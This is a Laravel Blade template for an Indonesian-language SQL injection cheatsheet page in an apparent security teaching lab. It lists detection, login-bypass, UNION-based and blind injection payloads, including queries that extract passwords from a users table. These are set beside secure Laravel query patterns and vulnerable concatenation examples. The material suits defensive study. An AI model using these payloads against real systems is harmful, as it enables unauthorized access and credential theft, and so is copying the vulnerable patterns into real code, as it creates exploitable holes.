@extends('layouts.app')
@section('title', 'SQL Injection Cheatsheet')
@section('content')
<div class="container-fluid px-0">

    <div class="d-flex align-items-center justify-content-between mb-4">
        <div>
            <h4 class="fw-bold mb-1">SQL Injection Cheatsheet</h4>
            <p class="text-muted small mb-0">Referensi lengkap: Payload testing & secure coding patterns.</p>
        </div>
        <a href="{{ route('sqli-lab.index') }}" class="btn btn-outline-secondary btn-sm px-3">
            <i class="bi bi-arrow-left me-1"></i> Menu
        </a>
    </div>

    <div class="alert alert-danger border-0 shadow-sm small mb-4">
        <i class="bi bi-exclamation-octagon-fill me-2"></i>
        Cheatsheet ini hanya untuk pembelajaran defensive security. Menggunakan teknik ini untuk menyerang sistem tanpa izin adalah <strong>ILEGAL</strong>.
    </div>

    <div class="row g-4">
        <div class="col-lg-6">
            {{-- Detection Payloads --}}
            <div class="card border-0 shadow-sm mb-4">
                <div class="card-body p-4">
                    <h6 class="fw-bold mb-3"><i class="bi bi-bug me-2 text-danger"></i>1. Detection Payloads</h6>
                    <div class="table-responsive">
                        <table class="table table-hover align-middle small mb-0">
                            <thead class="bg-light">
                                <tr>
                                    <th class="border-0 py-2 text-muted fw-bold">PAYLOAD</th>
                                    <th class="border-0 py-2 text-muted fw-bold">TUJUAN</th>
                                    <th class="border-0 py-2 text-muted fw-bold">EXPECTED</th>
                                </tr>
                            </thead>
                            <tbody>
                                @php $detections = [
                                    ["'",'Test string termination','SQL syntax error'],
                                    ['"','Test double quote','SQL syntax error'],
                                    ["' OR '1'='1",'Boolean true test','All records returned'],
                                    ["' OR '1'='2",'Boolean false test','No records'],
                                    ["1' ORDER BY 1--",'Column count','Normal / error'],
                                    ["' AND SLEEP(5)--",'Time-based blind','5 second delay'],
                                ]; @endphp
                                @foreach($detections as $d)
                                <tr>
                                    <td><code style="font-size:0.7rem">{{ $d[0] }}</code></td>
                                    <td class="text-muted">{{ $d[1] }}</td>
                                    <td class="text-muted">{{ $d[2] }}</td>
                                </tr>
                                @endforeach
                            </tbody>
                        </table>
                    </div>
                </div>
            </div>

            {{-- Comment Syntax --}}
            <div class="card border-0 shadow-sm mb-4">
                <div class="card-body p-4">
                    <h6 class="fw-bold mb-3"><i class="bi bi-chat-left-text me-2 text-warning"></i>2. Comment Syntax per Database</h6>
                    <div class="table-responsive">
                        <table class="table table-hover align-middle small mb-0">
                            <thead class="bg-light">
                                <tr>
                                    <th class="border-0 py-2 text-muted fw-bold">DATABASE</th>
                                    <th class="border-0 py-2 text-muted fw-bold">SINGLE LINE</th>
                                    <th class="border-0 py-2 text-muted fw-bold">MULTI LINE</th>
                                </tr>
                            </thead>
                            <tbody>
                                @php $dbs = [
                                    ['MySQL','# atau -- (spasi)','/* */'],
                                    ['PostgreSQL','-- ','/* */'],
                                    ['SQLite','-- ','/* */'],
                                    ['SQL Server','-- ','/* */'],
                                    ['Oracle','-- ','/* */'],
                                ]; @endphp
                                @foreach($dbs as $db)
                                <tr>
                                    <td class="fw-semibold">{{ $db[0] }}</td>
                                    <td><code style="font-size:0.7rem">{{ $db[1] }}</code></td>
                                    <td><code style="font-size:0.7rem">{{ $db[2] }}</code></td>
                                </tr>
                                @endforeach
                            </tbody>
                        </table>
                    </div>
                </div>
            </div>

            {{-- Auth Bypass --}}
            <div class="card border-0 shadow-sm mb-4">
                <div class="card-body p-4">
                    <h6 class="fw-bold mb-3"><i class="bi bi-key me-2 text-danger"></i>5. Authentication Bypass</h6>
                    <div class="table-responsive">
                        <table class="table table-hover align-middle small mb-0">
                            <thead class="bg-light">
                                <tr>
                                    <th class="border-0 py-2 text-muted fw-bold">USERNAME</th>
                                    <th class="border-0 py-2 text-muted fw-bold">PASSWORD</th>
                                    <th class="border-0 py-2 text-muted fw-bold">EFEK</th>
                                </tr>
                            </thead>
                            <tbody>
                                @php $bypasses = [
                                    ["admin'-- ","(anything)",'Login as admin'],
                                    ["' OR '1'='1","' OR '1'='1",'Login as first user'],
                                    ["' OR 1=1-- ","(anything)",'Login as first user'],
                                    ["admin'#","(anything)",'Login as admin (MySQL)'],
                                ]; @endphp
                                @foreach($bypasses as $b)
                                <tr>
                                    <td><code style="font-size:0.7rem">{{ $b[0] }}</code></td>
                                    <td class="text-muted">{{ $b[1] }}</td>
                                    <td class="text-muted">{{ $b[2] }}</td>
                                </tr>
                                @endforeach
                            </tbody>
                        </table>
                    </div>
                </div>
            </div>
        </div>

        <div class="col-lg-6">
            {{-- Union-Based --}}
            <div class="card border-0 shadow-sm mb-4">
                <div class="card-body p-4">
                    <h6 class="fw-bold mb-3"><i class="bi bi-union me-2 text-primary"></i>3. Union-Based Injection</h6>
                    <pre class="bg-dark text-light p-3 rounded-3 mb-0 small" style="font-size:0.72rem"><code><span class="text-muted">-- Step 1: Temukan jumlah kolom</span>
' ORDER BY 1-- , ' ORDER BY 2-- , ' ORDER BY 3--

<span class="text-muted">-- Step 2: Temukan kolom yang ditampilkan</span>
' UNION SELECT 1,2,3,4,5--
' UNION SELECT NULL,NULL,NULL,NULL,NULL--

<span class="text-muted">-- Step 3: Extract info database (MySQL)</span>
' UNION SELECT 1,version(),database(),user(),5--
' UNION SELECT 1,table_name,3,4,5 FROM information_schema.tables--

<span class="text-muted">-- Step 4: Extract data</span>
' UNION SELECT 1,username,password,email,5 FROM users--</code></pre>
                </div>
            </div>

            {{-- Blind SQLi --}}
            <div class="card border-0 shadow-sm mb-4">
                <div class="card-body p-4">
                    <h6 class="fw-bold mb-3"><i class="bi bi-eye-slash me-2 text-info"></i>4. Blind SQL Injection</h6>
                    <div class="row g-3">
                        <div class="col-12">
                            <div class="small fw-semibold text-muted mb-1">Boolean-Based:</div>
                            <pre class="bg-dark text-light p-2 rounded-3 mb-0 small" style="font-size:0.7rem"><code>' AND 1=1--   ← Normal
' AND 1=2--   ← Different
' AND SUBSTRING(username,1,1)='a'--
' AND SUBSTRING((SELECT password FROM users LIMIT 1),1,1)='p'--</code></pre>
                        </div>
                        <div class="col-12">
                            <div class="small fw-semibold text-muted mb-1">Time-Based:</div>
                            <pre class="bg-dark text-light p-2 rounded-3 mb-0 small" style="font-size:0.7rem"><code><span class="text-muted">-- MySQL</span>
' AND SLEEP(5)--
' AND IF(SUBSTRING(database(),1,1)='a', SLEEP(5), 0)--

<span class="text-muted">-- PostgreSQL</span>
'; SELECT pg_sleep(5)--

<span class="text-muted">-- SQL Server</span>
'; WAITFOR DELAY '0:0:5'--</code></pre>
                        </div>
                    </div>
                </div>
            </div>

            {{-- Prevention --}}
            <div class="card border-0 shadow-sm mb-4">
                <div class="card-body p-4">
                    <h6 class="fw-bold mb-3"><i class="bi bi-shield-check me-2 text-success"></i>6. Prevention Cheatsheet (Laravel)</h6>
                    <div class="small fw-semibold text-success mb-2">✅ LAKUKAN (SECURE)</div>
                    <pre class="bg-dark text-light p-3 rounded-3 mb-3 small" style="font-size:0.72rem"><code><span class="text-success">// Eloquent ORM (Recommended)</span>
User::where('email', $request->email)->first();
Product::where('name', 'LIKE', '%' . $search . '%')->get();

<span class="text-success">// Query Builder</span>
DB::table('users')->where('email', $email)->first();

<span class="text-success">// Parameter Binding</span>
DB::select('SELECT * FROM users WHERE email = ?', [$email]);
DB::select('SELECT * FROM users WHERE email = :email', ['email' => $email]);</code></pre>
                    <div class="small fw-semibold text-danger mb-2">❌ JANGAN LAKUKAN (VULNERABLE)</div>
                    <pre class="bg-dark text-light p-3 rounded-3 mb-0 small" style="font-size:0.72rem"><code><span class="text-danger">// String Concatenation</span>
$sql = "SELECT * FROM users WHERE email = '$email'";
DB::select($sql);  // VULNERABLE!

<span class="text-danger">// Variable dalam query string</span>
DB::select("SELECT * FROM users WHERE id = $id");

<span class="text-danger">// whereRaw tanpa binding</span>
User::whereRaw("email = '$email'")->get();</code></pre>
                </div>
            </div>
        </div>
    </div>

    {{-- Quick Reference --}}
    <div class="card border-0 shadow-sm mb-4">
        <div class="card-body p-4">
            <h6 class="fw-bold mb-3"><i class="bi bi-bookmark-star me-2 text-primary"></i>Quick Reference</h6>
            <div class="row g-3">
                <div class="col-6 col-md-3">
                    <div class="p-3 rounded-3 bg-danger bg-opacity-10 border border-danger border-opacity-25 text-center">
                        <div class="fw-semibold small text-danger mb-1">VULNERABLE</div>
                        <code style="font-size:0.7rem">"...WHERE x='$input'"</code>
                    </div>
                </div>
                <div class="col-6 col-md-3">
                    <div class="p-3 rounded-3 bg-success bg-opacity-10 border border-success border-opacity-25 text-center">
                        <div class="fw-semibold small text-success mb-1">ELOQUENT</div>
                        <code style="font-size:0.7rem">Model::where('x', $input)</code>
                    </div>
                </div>
                <div class="col-6 col-md-3">
                    <div class="p-3 rounded-3 bg-success bg-opacity-10 border border-success border-opacity-25 text-center">
                        <div class="fw-semibold small text-success mb-1">QUERY BUILDER</div>
                        <code style="font-size:0.7rem">DB::table()->where()</code>
                    </div>
                </div>
                <div class="col-6 col-md-3">
                    <div class="p-3 rounded-3 bg-success bg-opacity-10 border border-success border-opacity-25 text-center">
                        <div class="fw-semibold small text-success mb-1">BINDING</div>
                        <code style="font-size:0.7rem">DB::select('...?', [$x])</code>
                    </div>
                </div>
            </div>
        </div>
    </div>

    <div class="d-flex justify-content-between">
        <a href="{{ route('sqli-lab.secure-search') }}" class="btn btn-outline-success btn-sm px-4"><i class="bi bi-arrow-left me-1"></i> Secure Search</a>
        <a href="{{ route('sqli-lab.index') }}" class="btn btn-primary btn-sm px-4"><i class="bi bi-house me-1"></i> Menu</a>
    </div>
</div>
@endsection
